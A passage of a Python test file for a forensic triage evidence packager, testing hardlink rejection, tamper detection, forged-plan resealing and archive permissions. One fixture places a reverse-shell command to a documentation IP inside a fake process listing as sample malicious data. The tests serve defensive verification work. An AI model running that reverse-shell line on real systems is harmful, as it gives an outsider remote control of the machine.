    (art_dir / "linux_container_metadata.txt").write_text("0::/init.scope\n", encoding="utf-8")
    (art_dir / "linux_auth.log").write_text("Accepted publickey for ops\n", encoding="utf-8")
    (art_dir / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")

    bundle_dir = tmp_path / "bundle_plan_ver"
    archive_path = tmp_path / "bundle_plan_ver.tar.gz"
    pack_triage_evidence(
        plan=plan,
        artifacts_source=art_dir,
        output_dir=bundle_dir,
        archive_path=archive_path,
    )

    for target_path in (bundle_dir, archive_path):
        ver = verify_triage_evidence_bundle(target_path)
        assert ver["verified"] is True
        assert ver["integrity_ok"] is True
        sealed_plan = ver.get("plan")
        assert isinstance(sealed_plan, dict)
        assert sealed_plan["triage_id"] == plan["triage_id"]
        assert isinstance(sealed_plan.get("targets"), list)
        assert len(sealed_plan["targets"]) == 1
        assert sealed_plan["targets"][0]["asset_id"] == "lin-plan-ver"
        assert sealed_plan["targets"][0]["hostname"] == "lin-plan-ver.corp"

    # Tampering with sealed triage_plan.json fails closed and withholds 'plan'
    plan_file = bundle_dir / "triage_plan.json"
    plan_file.write_text(plan_file.read_text(encoding="utf-8") + " ", encoding="utf-8")
    ver_bad = verify_triage_evidence_bundle(bundle_dir)
    assert ver_bad["verified"] is False
    assert ver_bad["integrity_ok"] is False
    assert ver_bad.get("plan") is None


def test_adversarial_collector_skipped_optional_vs_required_semantics() -> None:
    """Optional rule-referenced 'skipped' stays CLEAN; required 'skipped' fails closed with collector_skipped."""
    pb = load_builtin_playbooks()["linux_service_container_privesc"]

    def _base_payloads() -> Dict[str, Dict[str, Any]]:
        raw_map = {
            "linux_processes.json": b'[{"pid":1,"ppid":0,"name":"systemd","deleted_exe":false}]',
            "linux_sockets.txt": b"tcp 0 0 0.0.0.0:443 LISTEN\n",
            "linux_container_metadata.txt": b"0::/init.scope\n",
            "linux_auth.log": b"Accepted publickey for ops\n",
            "linux_persistence.txt": b"# clean\n",
        }
        return {
            fn: {
                "sha256": _sha256_bytes(raw),
                "size_bytes": len(raw),
                "bytes": raw,
                "collector_status": "collected",
                "truncated": False,
            }
            for fn, raw in raw_map.items()
        }

    # 1. Optional rule-referenced artifact (linux_web_proxy.log, required=False) with status='skipped' -> CLEAN
    opt_skipped = _base_payloads()
    opt_skipped["linux_web_proxy.log"] = {
        "sha256": _sha256_bytes(b""),
        "size_bytes": 0,
        "bytes": b"",
        "collector_status": "skipped",
        "truncated": False,
    }
    res_opt = analyze_target_artifacts(playbook=pb, artifact_payloads=opt_skipped, asset_id="lin-opt-skip")
    assert res_opt["verdict"] == VERDICT_CLEAN
    assert res_opt["missing_required_artifacts"] == []

    # 2. Optional rule-referenced artifact with status='error' still fails closed -> INCONCLUSIVE (collector_error)
    opt_err = _base_payloads()
    opt_err["linux_web_proxy.log"] = {
        "sha256": _sha256_bytes(b""),
        "size_bytes": 0,
        "bytes": b"",
        "collector_status": "error",
        "truncated": False,
    }
    res_opt_err = analyze_target_artifacts(playbook=pb, artifact_payloads=opt_err, asset_id="lin-opt-err")
    assert res_opt_err["verdict"] == VERDICT_INCONCLUSIVE
    assert any(
        m.get("filename") == "linux_web_proxy.log" and m.get("reason") == "collector_error"
        for m in res_opt_err["missing_required_artifacts"]
    )

    # 3. Required artifact (linux_auth.log, required=True) with status='skipped' -> INCONCLUSIVE (collector_skipped)
    req_skipped = _base_payloads()
    req_skipped["linux_auth.log"]["collector_status"] = "skipped"
    res_req = analyze_target_artifacts(playbook=pb, artifact_payloads=req_skipped, asset_id="lin-req-skip")
    assert res_req["verdict"] == VERDICT_INCONCLUSIVE
    assert res_req["escalation_required"] is False
    assert any(
        m.get("filename") == "linux_auth.log" and m.get("reason") == "collector_skipped"
        for m in res_req["missing_required_artifacts"]
    )


# ==============================================================================
# PHASE 2 PRE-RELEASE REMEDIATION GATE TESTS (F-PR-01/02/03/06/07/08)
# ==============================================================================


def test_hardlink_fstat_and_snapshot_overwrite_fail_closed(tmp_path: Path) -> None:
    """F-PR-01: POSIX regular-file hardlinks (st_nlink > 1) fail closed across triage, ML, YAML, rollback & DB snapshot."""
    from vulnparse_pin.core.assets_context import (
        atomic_write_yaml_bytes,
        discover_yaml_overlay_files,
        read_regular_yaml_bytes_safe,
    )
    from vulnparse_pin.core.deferral_tx import _safe_unlink_non_symlink
    from vulnparse_pin.io.pfhandler import FilePathError, PermFileHandler
    from vulnparse_pin.ml.registry import ModelIntegrityError, _read_verified_regular_bytes
    from vulnparse_pin.storage.db import (
        _copy_snapshot_file_0600,
        copy_readonly_duckdb_snapshot,
        open_for_write_non_pfh,
    )
    from vulnparse_pin.triage.playbook_loader import safe_read_regular_bytes
    from vulnparse_pin.triage.script_compiler import _safe_atomic_write_bytes

    import logging

    if os.name != "posix":
        return

    pfh = PermFileHandler(
        logging.getLogger("test_triage_forensic_runner"),
        allowed_roots=[tmp_path],
        enforce_roots_on_write=True,
        forbid_symlinks_read=True,
        forbid_symlinks_write=True,
        file_mode=0o600,
    )

    # 1. safe_read_regular_bytes (with and without PFH) rejects hardlinked regular files
    victim = tmp_path / "victim_secret.txt"
    victim.write_bytes(b"ORIGINAL_SENSITIVE_CONTENT\n")
    hl_read = tmp_path / "hl_read.txt"
    os.link(victim, hl_read)

    with pytest.raises(ValueError, match="hardlink"):
        safe_read_regular_bytes(hl_read, max_bytes=4096, label="test file")
    with pytest.raises(ValueError, match="hardlink"):
        safe_read_regular_bytes(hl_read, max_bytes=4096, label="test file", pfh=pfh)

    # 1b. Hardlinked custom playbook YAML fails closed in load_playbooks_from_dir
    pb_dir_hl = tmp_path / "pb_dir_hl"
    pb_dir_hl.mkdir()
    os.link(victim, pb_dir_hl / "evil.yaml")
    with pytest.raises(ValueError, match="hardlink"):
        load_playbooks_from_dir(pb_dir_hl, pfh=pfh)

    # 2. script_compiler._safe_atomic_write_bytes rejects pre-hardlinked destination and preserves victim
    hl_write = tmp_path / "hl_write_dst.txt"
    os.link(victim, hl_write)
    with pytest.raises(ValueError, match="hardlink"):
        _safe_atomic_write_bytes(
            hl_write,
            b"OVERWRITTEN",
            pfh=pfh,
            label="atomic target",
            file_mode=0o600,
        )
    assert victim.read_bytes() == b"ORIGINAL_SENSITIVE_CONTENT\n"

    # 3. ml/registry._read_verified_regular_bytes rejects hardlinked regular file
    with pytest.raises(ModelIntegrityError, match="hardlink"):
        _read_verified_regular_bytes(hl_read, max_bytes=65536, label="ML Model")

    # 4. core/assets_context (read, overlay discovery, atomic write) rejects hardlinked YAML
    yaml_victim = tmp_path / "yaml_victim.yaml"
    yaml_victim.write_bytes(b"decisions: []\n")
    yaml_hl = tmp_path / "yaml_hl.yaml"
    os.link(yaml_victim, yaml_hl)
    with pytest.raises(ValueError, match="hardlink"):
        read_regular_yaml_bytes_safe(yaml_hl, label="YAML Config", pfh=pfh)
    with pytest.raises(ValueError, match="hardlink"):
        discover_yaml_overlay_files(yaml_hl, label="YAML Config", pfh=pfh)
    overlay_dir_hl = tmp_path / "overlay_dir_hl"
    overlay_dir_hl.mkdir()
    os.link(yaml_victim, overlay_dir_hl / "frag.yaml")
    with pytest.raises(ValueError, match="hardlink"):
        discover_yaml_overlay_files(overlay_dir_hl, label="YAML Config", pfh=pfh)
    with pytest.raises(ValueError, match="hardlink"):
        atomic_write_yaml_bytes(yaml_hl, b"decisions:\n  - id: bad\n", label="YAML Config", pfh=pfh)
    assert yaml_victim.read_bytes() == b"decisions: []\n"

    # 5. core/deferral_tx._safe_unlink_non_symlink refuses to unlink hardlinked regular file
    with pytest.raises(FilePathError, match="hardlink"):
        _safe_unlink_non_symlink(yaml_hl, pfh=pfh, label="YAML rollback target")
    assert yaml_hl.exists() and yaml_victim.exists()

    # 6. storage/db: open_for_write_non_pfh, _copy_snapshot_file_0600, copy_readonly_duckdb_snapshot
    with pytest.raises(ValueError, match="hardlink"):
        with open_for_write_non_pfh(hl_write, label="non-pfh target") as fh:
            fh.write("should not write")
    assert victim.read_bytes() == b"ORIGINAL_SENSITIVE_CONTENT\n"

    src_db = tmp_path / "snap_src.duckdb"
    with VppDatabase(src_db) as sdb:
        sdb.execute(
            "INSERT INTO runs (run_id, created_at_utc, vpp_version, profile) VALUES (?, ?, ?, ?)",
            ["run_snap_hl", "2026-06-01T00:00:00Z", "2.2.0", "bod-26-04"],
        )

    # 6a. Pre-hardlinked destination for _copy_snapshot_file_0600 and copy_readonly_duckdb_snapshot
    snap_victim = tmp_path / "snap_victim.dat"
    snap_victim.write_bytes(b"MUST_NOT_BE_TRUNCATED_BY_SNAPSHOT")
    snap_dst_hl = tmp_path / "snap_dst_hl.duckdb"
    os.link(snap_victim, snap_dst_hl)
    src_st = os.lstat(src_db)
    with pytest.raises(ValueError, match="hardlink"):
        _copy_snapshot_file_0600(
            src_db,
            snap_dst_hl,
            label="DuckDB Workspace",
            pfh=pfh,
            expected_dev_ino=(src_st.st_dev, src_st.st_ino),
            allow_missing_src=False,
        )
    assert snap_victim.read_bytes() == b"MUST_NOT_BE_TRUNCATED_BY_SNAPSHOT"
    assert snap_dst_hl.exists()

    with pytest.raises(ValueError, match="hardlink"):
        copy_readonly_duckdb_snapshot(src_db, snap_dst_hl, pfh=pfh)
    assert snap_victim.read_bytes() == b"MUST_NOT_BE_TRUNCATED_BY_SNAPSHOT"
    assert snap_dst_hl.exists()

    # 6a-ii. Pre-hardlinked WAL destination also fails closed and preserves victim
    snap_wal_dst = tmp_path / "snap_wal_hl.duckdb"
    snap_wal_hl = Path(f"{snap_wal_dst}.wal")
    os.link(snap_victim, snap_wal_hl)
    with pytest.raises(ValueError, match="hardlink"):
        copy_readonly_duckdb_snapshot(src_db, snap_wal_dst, pfh=pfh)
    assert snap_victim.read_bytes() == b"MUST_NOT_BE_TRUNCATED_BY_SNAPSHOT"
    assert snap_wal_hl.exists()

    # 6b. Hardlinked source file fails closed
    src_hl = tmp_path / "snap_src_hl.duckdb"
    os.link(src_db, src_hl)
    with pytest.raises(ValueError, match="hardlink"):
        copy_readonly_duckdb_snapshot(src_hl, tmp_path / "snap_out_fail.duckdb", pfh=pfh)
    src_hl.unlink()

    # 6c. Normal atomic snapshot copy works cleanly with 0o600 perms and zero leaked temp files
    snap_ok_dir = tmp_path / "snap_ok_dir"
    snap_ok = snap_ok_dir / "copy.duckdb"
    copy_readonly_duckdb_snapshot(src_db, snap_ok, pfh=pfh)
    assert snap_ok.is_file()
    assert stat.S_IMODE(os.lstat(snap_ok).st_mode) == 0o600
    assert [p.name for p in snap_ok_dir.iterdir()] == ["copy.duckdb"]

    # 7. Triage pack_triage_evidence & verify_triage_evidence_bundle reject hardlinked files
    #    (while normal nested directories with st_nlink >= 2 continue to succeed!)
    db = _create_test_db(
        tmp_path,
        run_id="run_hl_triage",
        assets=[{"asset_id": "lin-hl", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-hl", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_hl_triage", ml_mode="off")
    finally:
        db.close()

    art_dir_hl = tmp_path / "art_dir_hl"
    art_dir_hl.mkdir()
    os.link(victim, art_dir_hl / "linux_auth.log")
    with pytest.raises(ValueError, match="hardlink"):
        pack_triage_evidence(plan=plan, artifacts_source=art_dir_hl, output_dir=tmp_path / "out_hl_dir")

    # Pack a clean bundle (including nested subdirs where dir st_nlink >= 3) and test archive + bundle verify
    clean_arts = tmp_path / "art_clean_hl"
    (clean_arts / "lin-hl").mkdir(parents=True)
    assert os.lstat(clean_arts).st_nlink >= 3
    (clean_arts / "lin-hl" / "linux_processes.json").write_text(
        '[{"pid":1,"ppid":0,"name":"systemd"}]', encoding="utf-8"
    )
    (clean_arts / "lin-hl" / "linux_sockets.txt").write_text("tcp 0 0 0.0.0.0:443 LISTEN\n", encoding="utf-8")
    (clean_arts / "lin-hl" / "linux_container_metadata.txt").write_text("0::/init.scope\n", encoding="utf-8")
    (clean_arts / "lin-hl" / "linux_auth.log").write_text("Accepted publickey for ops\n", encoding="utf-8")
    (clean_arts / "lin-hl" / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")

    bundle_dir = tmp_path / "bundle_hl_ok"
    archive_path = tmp_path / "bundle_hl_ok.tar.gz"
    pack_triage_evidence(
        plan=plan,
        artifacts_source=clean_arts,
        output_dir=bundle_dir,
        archive_path=archive_path,
        pfh=pfh,
    )
    assert verify_triage_evidence_bundle(bundle_dir, pfh=pfh)["verified"] is True
    assert verify_triage_evidence_bundle(archive_path, pfh=pfh)["verified"] is True

    # Hardlinked archive target fails closed on verify AND pack
    archive_hl = tmp_path / "bundle_hl_alias.tar.gz"
    os.link(archive_path, archive_hl)
    with pytest.raises(ValueError, match="hardlink"):
        verify_triage_evidence_bundle(archive_hl, pfh=pfh)
    with pytest.raises(ValueError, match="hardlink"):
        pack_triage_evidence(plan=plan, artifacts_source=archive_hl, output_dir=tmp_path / "out_hl_arch")
    archive_hl.unlink()

    # Hardlinked sealed file inside bundle directory fails verification closed
    report_alias = tmp_path / "report_hl_alias.md"
    os.link(bundle_dir / "TRIAGE_REPORT.md", report_alias)
    ver_hl_inside = verify_triage_evidence_bundle(bundle_dir, pfh=pfh)
    assert ver_hl_inside["verified"] is False
    assert ver_hl_inside["integrity_ok"] is False
    assert any("hardlink" in err.lower() for err in ver_hl_inside["errors"])
    report_alias.unlink()


def test_pack_rejects_unmanifested_files_and_basename_collisions(tmp_path: Path) -> None:
    """F-PR-02: Unlisted files under manifested scopes emit unlisted_artifact; duplicate basenames fail closed."""
    db = _create_test_db(
        tmp_path,
        run_id="run_fpr02",
        assets=[{"asset_id": "lin-fpr02", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-fpr02", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_fpr02", ml_mode="off")
    finally:
        db.close()

    clean_files = {
        "linux_processes.json": b'[{"pid":1,"ppid":0,"name":"systemd"}]',
        "linux_sockets.txt": b"tcp 0 0 0.0.0.0:443 LISTEN\n",
        "linux_container_metadata.txt": b"0::/init.scope\n",
        "linux_auth.log": b"Accepted publickey for ops\n",
        "linux_persistence.txt": b"# clean\n",
    }

    def _seed_manifested_dir(base: Path) -> None:
        base.mkdir(parents=True, exist_ok=True)
        cm_rows = []
        for fn, raw in clean_files.items():
            (base / fn).write_bytes(raw)
            cm_rows.append({"filename": fn, "sha256": _sha256_bytes(raw), "status": "collected"})
        (base / "collection_manifest.json").write_text(
            json.dumps({"schema_version": "CollectionManifest@1.0", "artifacts": cm_rows}),
            encoding="utf-8",
        )

    # 1. Extra undeclared file under manifested <slug>/ scope -> unlisted_artifact -> SUSPICIOUS_ESCALATE_IR
    unlisted_root = tmp_path / "arts_unlisted"
    slug_dir = unlisted_root / "lin-fpr02"
    _seed_manifested_dir(slug_dir)
    (slug_dir / "rogue_unlisted.txt").write_text("rogue payload\n", encoding="utf-8")

    manifest_unlisted = pack_triage_evidence(
        plan=plan,
        artifacts_source=unlisted_root,
        output_dir=tmp_path / "bundle_unlisted",
    )
    validate_triage_evidence_manifest_schema(manifest_unlisted)
    assert manifest_unlisted["analysis"]["verdict"] == VERDICT_SUSPICIOUS
    assert manifest_unlisted["analysis"]["escalation_required"] is True
    anoms = manifest_unlisted["analysis"]["tamper_anomalies"]
    assert any(
        a.get("anomaly_type") == "unlisted_artifact"
        and a.get("artifact_filename") == "lin-fpr02/rogue_unlisted.txt"
        for a in anoms
    )

    # 2. Basename flattening collision (<slug>/linux_processes.json + <slug>/zzz/linux_processes.json)
    #    MUST fail closed in BOTH normal and hash_only_artifacts=True modes!
    coll_root = tmp_path / "arts_collision"
    coll_slug = coll_root / "lin-fpr02"
    _seed_manifested_dir(coll_slug)
    (coll_slug / "linux_processes.json").write_text(
        '[{"pid":4242,"ppid":1,"name":"bash","cmdline":"bash -i >& /dev/tcp/198.51.100.99/4444 0>&1","deleted_exe":true}]',
        encoding="utf-8",
    )
    (coll_slug / "zzz").mkdir()
    (coll_slug / "zzz" / "linux_processes.json").write_text(
        '[{"pid":1,"ppid":0,"name":"systemd","deleted_exe":false}]',
        encoding="utf-8",
    )

    for idx, hash_only in enumerate((False, True)):
        with pytest.raises(ValueError, match="Ambiguous duplicate artifact basename"):
            pack_triage_evidence(
                plan=plan,
                artifacts_source=coll_root,
                output_dir=tmp_path / f"bundle_coll_{idx}",
                hash_only_artifacts=hash_only,
            )

    # 1b. Extra undeclared file under root-level collection_manifest.json (scope_prefix == "")
    unlisted_flat = tmp_path / "arts_unlisted_flat"
    _seed_manifested_dir(unlisted_flat)
    (unlisted_flat / "extra_flat_rogue.txt").write_text("rogue flat\n", encoding="utf-8")
    manifest_unlisted_flat = pack_triage_evidence(
        plan=plan,
        artifacts_source=unlisted_flat,
        output_dir=tmp_path / "bundle_unlisted_flat",
    )
    validate_triage_evidence_manifest_schema(manifest_unlisted_flat)
    assert manifest_unlisted_flat["analysis"]["verdict"] == VERDICT_SUSPICIOUS
    assert any(
        a.get("anomaly_type") == "unlisted_artifact"
        and a.get("artifact_filename") == "extra_flat_rogue.txt"
        for a in manifest_unlisted_flat["analysis"]["tamper_anomalies"]
    )

    # 3. Single only_dir fallback collision (no matching slug prefix) MUST also fail closed
    only_root = tmp_path / "arts_only_dir_collision"
    only_sub = only_root / "host_export_bundle"
    only_sub.mkdir(parents=True)
    for fn, raw in clean_files.items():
        (only_sub / fn).write_bytes(raw)
    (only_sub / "zzz").mkdir()
    (only_sub / "zzz" / "linux_processes.json").write_text("[]", encoding="utf-8")

    for idx, hash_only in enumerate((False, True)):
        with pytest.raises(ValueError, match="Ambiguous duplicate artifact basename"):
            pack_triage_evidence(
                plan=plan,
                artifacts_source=only_root,
                output_dir=tmp_path / f"bundle_only_coll_{idx}",
                hash_only_artifacts=hash_only,
            )


    # 4. Mixed root + nested duplicate basename collision (no collection_manifest.json) fails closed
    mixed_root = tmp_path / "arts_mixed_root_collision"
    mixed_root.mkdir(parents=True)
    for fn, raw in clean_files.items():
        (mixed_root / fn).write_bytes(raw)
    (mixed_root / "zzz").mkdir()
    (mixed_root / "zzz" / "linux_processes.json").write_text("[]", encoding="utf-8")
    with pytest.raises(ValueError, match="Ambiguous duplicate artifact basename"):
        pack_triage_evidence(
            plan=plan,
            artifacts_source=mixed_root,
            output_dir=tmp_path / "bundle_mixed_root_coll",
        )


def test_verify_rejects_plan_manifest_scope_mismatch(tmp_path: Path) -> None:
    """F-PR-03: verify_triage_evidence_bundle enforces strict triage_plan.json vs manifest.scope parity."""
    import hmac as _hmac

    db = _create_test_db(
        tmp_path,
        run_id="run_fpr03",
        assets=[{"asset_id": "lin-fpr03", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-fpr03", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_fpr03", ml_mode="off")
    finally:
        db.close()

    art_dir = tmp_path / "arts_fpr03"
    art_dir.mkdir()
    (art_dir / "linux_processes.json").write_text('[{"pid":1,"ppid":0,"name":"systemd"}]', encoding="utf-8")
    (art_dir / "linux_sockets.txt").write_text("tcp 0 0 0.0.0.0:443 LISTEN\n", encoding="utf-8")
    (art_dir / "linux_container_metadata.txt").write_text("0::/init.scope\n", encoding="utf-8")
    (art_dir / "linux_auth.log").write_text("Accepted publickey for ops\n", encoding="utf-8")
    (art_dir / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")

    hmac_secret = "fpr03-parity-hmac-secret"

    def _reseal_with_mutated_plan(case_name: str, mutator) -> Dict[str, Any]:
        bdir = tmp_path / f"bundle_fpr03_{case_name}"
        pack_triage_evidence(
            plan=plan,
            artifacts_source=art_dir,
            output_dir=bdir,
            hmac_key=hmac_secret,
        )
        plan_path = bdir / "triage_plan.json"
        plan_obj = json.loads(plan_path.read_text(encoding="utf-8"))
        mutator(plan_obj)
        new_plan_bytes = (
            json.dumps(plan_obj, indent=2, sort_keys=True, ensure_ascii=True) + "\n"
        ).encode("utf-8")
        plan_path.write_bytes(new_plan_bytes)
        new_plan_sha = _sha256_bytes(new_plan_bytes)

        # Re-seal SHA256SUMS + manifest.integrity + HMAC so cryptographic hashes pass
        # and ONLY triage_plan.json <-> manifest parity catches the forged scope!
        sums_path = bdir / "SHA256SUMS"
        new_lines = []
        for line in sums_path.read_text(encoding="utf-8").splitlines():
            if line.endswith("  triage_plan.json"):
                new_lines.append(f"{new_plan_sha}  triage_plan.json")
            else:
                new_lines.append(line)
        new_sums_bytes = ("\n".join(new_lines) + "\n").encode("utf-8")
        sums_path.write_bytes(new_sums_bytes)

        manifest_path = bdir / "triage_evidence_manifest.json"
        m_obj = json.loads(manifest_path.read_text(encoding="utf-8"))
        canon_body = triage_packager._canonical_manifest_body_bytes(m_obj)
        m_obj["integrity"]["payload_sha256"] = _sha256_bytes(canon_body)
        m_obj["integrity"]["sha256sums_sha256"] = _sha256_bytes(new_sums_bytes)
        m_obj["integrity"]["hmac_sha256"] = _hmac.new(
            hmac_secret.encode("utf-8"),
            canon_body + b"\n" + new_sums_bytes,
            hashlib.sha256,
        ).hexdigest()
        manifest_path.write_text(json.dumps(m_obj, indent=2, sort_keys=True) + "\n", encoding="utf-8")

        return verify_triage_evidence_bundle(bdir, hmac_key=hmac_secret, require_hmac=True)

    # Case 1: Extra CVE injected into triage_plan.json
    r_cve = _reseal_with_mutated_plan(
        "extra_cve",
        lambda p: p["targets"][0]["cves"].append("CVE-2025-99999"),
    )
    assert r_cve["verified"] is False
    assert r_cve["integrity_ok"] is False
    assert r_cve["plan"] is None
    assert any("cves" in e.lower() for e in r_cve["errors"])

    # Case 2: Extra finding_id injected into triage_plan.json
    r_fid = _reseal_with_mutated_plan(
        "extra_finding",
        lambda p: p["targets"][0]["finding_ids"].append("f-forged-999"),
    )
    assert r_fid["verified"] is False
    assert r_fid["integrity_ok"] is False
    assert r_fid["plan"] is None
    assert any("finding_ids" in e.lower() for e in r_fid["errors"])

    # Case 3: Mismatched run_id
    r_rid = _reseal_with_mutated_plan(
        "bad_run_id",
        lambda p: p.__setitem__("run_id", "run_other_forged"),
    )
    assert r_rid["verified"] is False
    assert r_rid["integrity_ok"] is False
    assert r_rid["plan"] is None
    assert any("run_id" in e.lower() for e in r_rid["errors"])

    # Case 4: Mismatched triage_id
    r_tid = _reseal_with_mutated_plan(
        "bad_triage_id",
        lambda p: p.__setitem__("triage_id", "trg_v1_deadbeefdeadbeef"),
    )
    assert r_tid["verified"] is False
    assert r_tid["integrity_ok"] is False
    assert r_tid["plan"] is None
    assert any("triage_id" in e.lower() for e in r_tid["errors"])

    # Case 5: Wrong schema_version & malformed targets
    r_schema = _reseal_with_mutated_plan(
        "bad_schema",
        lambda p: p.__setitem__("schema_version", "TriagePlan@9.9"),
    )
    assert r_schema["verified"] is False
    assert r_schema["integrity_ok"] is False
    assert r_schema["plan"] is None
    assert any("schema_version" in e.lower() for e in r_schema["errors"])

    # Case 6: Mismatched asset_id & non-list targets
    r_asset = _reseal_with_mutated_plan(
        "bad_asset_id",
        lambda p: p["targets"][0].__setitem__("asset_id", "forged-asset-99"),
    )
    assert r_asset["verified"] is False
    assert r_asset["integrity_ok"] is False
    assert r_asset["plan"] is None
    assert any("asset_ids" in e.lower() for e in r_asset["errors"])

    r_targets_type = _reseal_with_mutated_plan(
        "bad_targets_type",
        lambda p: p.__setitem__("targets", "not-a-list"),
    )
    assert r_targets_type["verified"] is False
    assert r_targets_type["integrity_ok"] is False
    assert r_targets_type["plan"] is None
    assert any("targets" in e.lower() for e in r_targets_type["errors"])

    # Case 7: Forged triage_plan.json inside a .tar.gz archive also fails closed
    bad_dir = tmp_path / "bundle_fpr03_extra_cve"
    bad_blobs = {}
    for p in sorted(bad_dir.rglob("*")):
        if p.is_file():
            bad_blobs[p.relative_to(bad_dir).as_posix()] = p.read_bytes()
    bad_tgz = tmp_path / "bundle_fpr03_extra_cve.tar.gz"
    bad_tgz.write_bytes(_build_deterministic_targz_bytes(bad_blobs))
    r_tgz = verify_triage_evidence_bundle(bad_tgz, hmac_key=hmac_secret, require_hmac=True)
    assert r_tgz["verified"] is False
    assert r_tgz["integrity_ok"] is False
    assert r_tgz["plan"] is None
    assert any("cves" in e.lower() for e in r_tgz["errors"])

    # Case 8 (F-PR-03-BYPASS): Stripping triage_plan.json from disk AND SHA256SUMS
    # (with cleanly recomputed integrity hashes & valid HMAC) MUST fail closed for both dir and .tar.gz!
    stripped_dir = tmp_path / "bundle_fpr03_stripped_plan"
    pack_triage_evidence(
        plan=plan,
        artifacts_source=art_dir,
        output_dir=stripped_dir,
        hmac_key=hmac_secret,
    )
    (stripped_dir / "triage_plan.json").unlink()
    sums_path = stripped_dir / "SHA256SUMS"
    kept_lines = [
        ln
        for ln in sums_path.read_text(encoding="utf-8").splitlines()
        if ln and not ln.endswith("  triage_plan.json")
    ]
    new_sums_bytes = ("\n".join(kept_lines) + "\n").encode("utf-8")
    sums_path.write_bytes(new_sums_bytes)

    manifest_path = stripped_dir / "triage_evidence_manifest.json"
    m_obj = json.loads(manifest_path.read_text(encoding="utf-8"))
    canon_body = triage_packager._canonical_manifest_body_bytes(m_obj)
    m_obj["integrity"]["payload_sha256"] = _sha256_bytes(canon_body)
    m_obj["integrity"]["sha256sums_sha256"] = _sha256_bytes(new_sums_bytes)
    m_obj["integrity"]["hmac_sha256"] = _hmac.new(
        hmac_secret.encode("utf-8"),
        canon_body + b"\n" + new_sums_bytes,
        hashlib.sha256,
    ).hexdigest()
    manifest_path.write_text(json.dumps(m_obj, indent=2, sort_keys=True) + "\n", encoding="utf-8")

    stripped_blobs = {
        p.relative_to(stripped_dir).as_posix(): p.read_bytes()
        for p in sorted(stripped_dir.rglob("*"))
        if p.is_file()
    }
    stripped_tgz = tmp_path / "bundle_fpr03_stripped_plan.tar.gz"
    stripped_tgz.write_bytes(_build_deterministic_targz_bytes(stripped_blobs))

    for target_bundle in (stripped_dir, stripped_tgz):
        r_stripped = verify_triage_evidence_bundle(
            target_bundle, hmac_key=hmac_secret, require_hmac=True
        )
        assert r_stripped["verified"] is False
        assert r_stripped["integrity_ok"] is False
        assert r_stripped["plan"] is None
        assert any(
            "missing required sealed 'triage_plan.json'" in e.lower()
            for e in r_stripped["errors"]
        )


def test_linux_collector_retains_0700_mode_with_pfh_and_in_targz_and_pax_long_paths(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """F-PR-06: scripts/*.sh retains 0o700 under PFH & PAX tar.gz, PAX handles >100-byte names deterministically, and sealed cap has zero off-by-one."""
    import logging

    from vulnparse_pin.io.pfhandler import PermFileHandler

    db = _create_test_db(
        tmp_path,
        run_id="run_fpr06",
        assets=[{"asset_id": "lin-mode-01", "os": "Ubuntu 24.04"}],
        findings=[{"finding_id": "f-1", "asset_id": "lin-mode-01", "primary_cve": "CVE-2024-21626"}],
    )
    try:
        plan = build_triage_plan(db, run_id="run_fpr06", ml_mode="off")
    finally:
        db.close()

    pfh = PermFileHandler(
        logging.getLogger("test_triage_forensic_runner"),
        allowed_roots=[tmp_path],
        enforce_roots_on_write=True,
        forbid_symlinks_read=True,
        forbid_symlinks_write=True,
        file_mode=0o600,
    )

    # 1. write_triage_plan_kit with PFH (file_mode=0o600) MUST retain 0o700 on scripts/*.sh
    kit_dir = tmp_path / "kit_pfh"
    written_kit = write_triage_plan_kit(plan, kit_dir, pfh=pfh)
    sh_rel = next(k for k in written_kit if k.startswith("scripts/") and k.endswith(".sh"))
    if os.name == "posix":
        assert stat.S_IMODE(os.lstat(kit_dir / sh_rel).st_mode) == 0o700
        assert stat.S_IMODE(os.lstat(kit_dir / "triage_plan.json").st_mode) == 0o600

    # 2. pack_triage_evidence with PFH retains 0o700 on disk AND inside PAX .tar.gz
    art_dir = tmp_path / "arts_fpr06"
    art_dir.mkdir()
    (art_dir / "linux_processes.json").write_text('[{"pid":1,"ppid":0,"name":"systemd"}]', encoding="utf-8")
    (art_dir / "linux_sockets.txt").write_text("tcp 0 0 0.0.0.0:443 LISTEN\n", encoding="utf-8")
    (art_dir / "linux_container_metadata.txt").write_text("0::/init.scope\n", encoding="utf-8")
    (art_dir / "linux_auth.log").write_text("Accepted publickey for ops\n", encoding="utf-8")
    (art_dir / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")

    bundle_dir = tmp_path / "bundle_fpr06"
    archive_path = tmp_path / "bundle_fpr06.tar.gz"
    pack_triage_evidence(
        plan=plan,
        artifacts_source=art_dir,
        output_dir=bundle_dir,
        archive_path=archive_path,
        pfh=pfh,
    )

    if os.name == "posix":
        assert stat.S_IMODE(os.lstat(bundle_dir / sh_rel).st_mode) == 0o700
        assert stat.S_IMODE(os.lstat(bundle_dir / "triage_evidence_manifest.json").st_mode) == 0o600

    with tarfile.open(archive_path, mode="r:gz") as tf:
        members = {m.name: m for m in tf.getmembers()}
        assert sh_rel in members
        assert members[sh_rel].mode == 0o700
        assert members["triage_plan.json"].mode == 0o644
        assert members["scripts"].mode == 0o755
        for m in members.values():
            assert m.mtime == 0
            assert m.uid == 0 and m.gid == 0
            assert m.uname == "root" and m.gname == "root"

    # 3. PAX_FORMAT supports >100-byte single filename component & >255-byte total paths bit-for-bit deterministically
    long_component = "artifact_" + ("x" * 115) + ".json"
    long_rel = f"artifacts/{'segment_' + 'a' * 60}/{'segment_' + 'b' * 60}/{long_component}"
    assert len(long_component) > 100
    assert len(long_rel) > 255
    pax_blobs = {
        long_rel: b'{"ok":true}\n',
        "scripts/collect_linux_longhost.sh": b"#!/bin/sh\necho ok\n",
    }
    tgz_1 = _build_deterministic_targz_bytes(pax_blobs)
    tgz_2 = _build_deterministic_targz_bytes(pax_blobs)
    assert tgz_1 == tgz_2
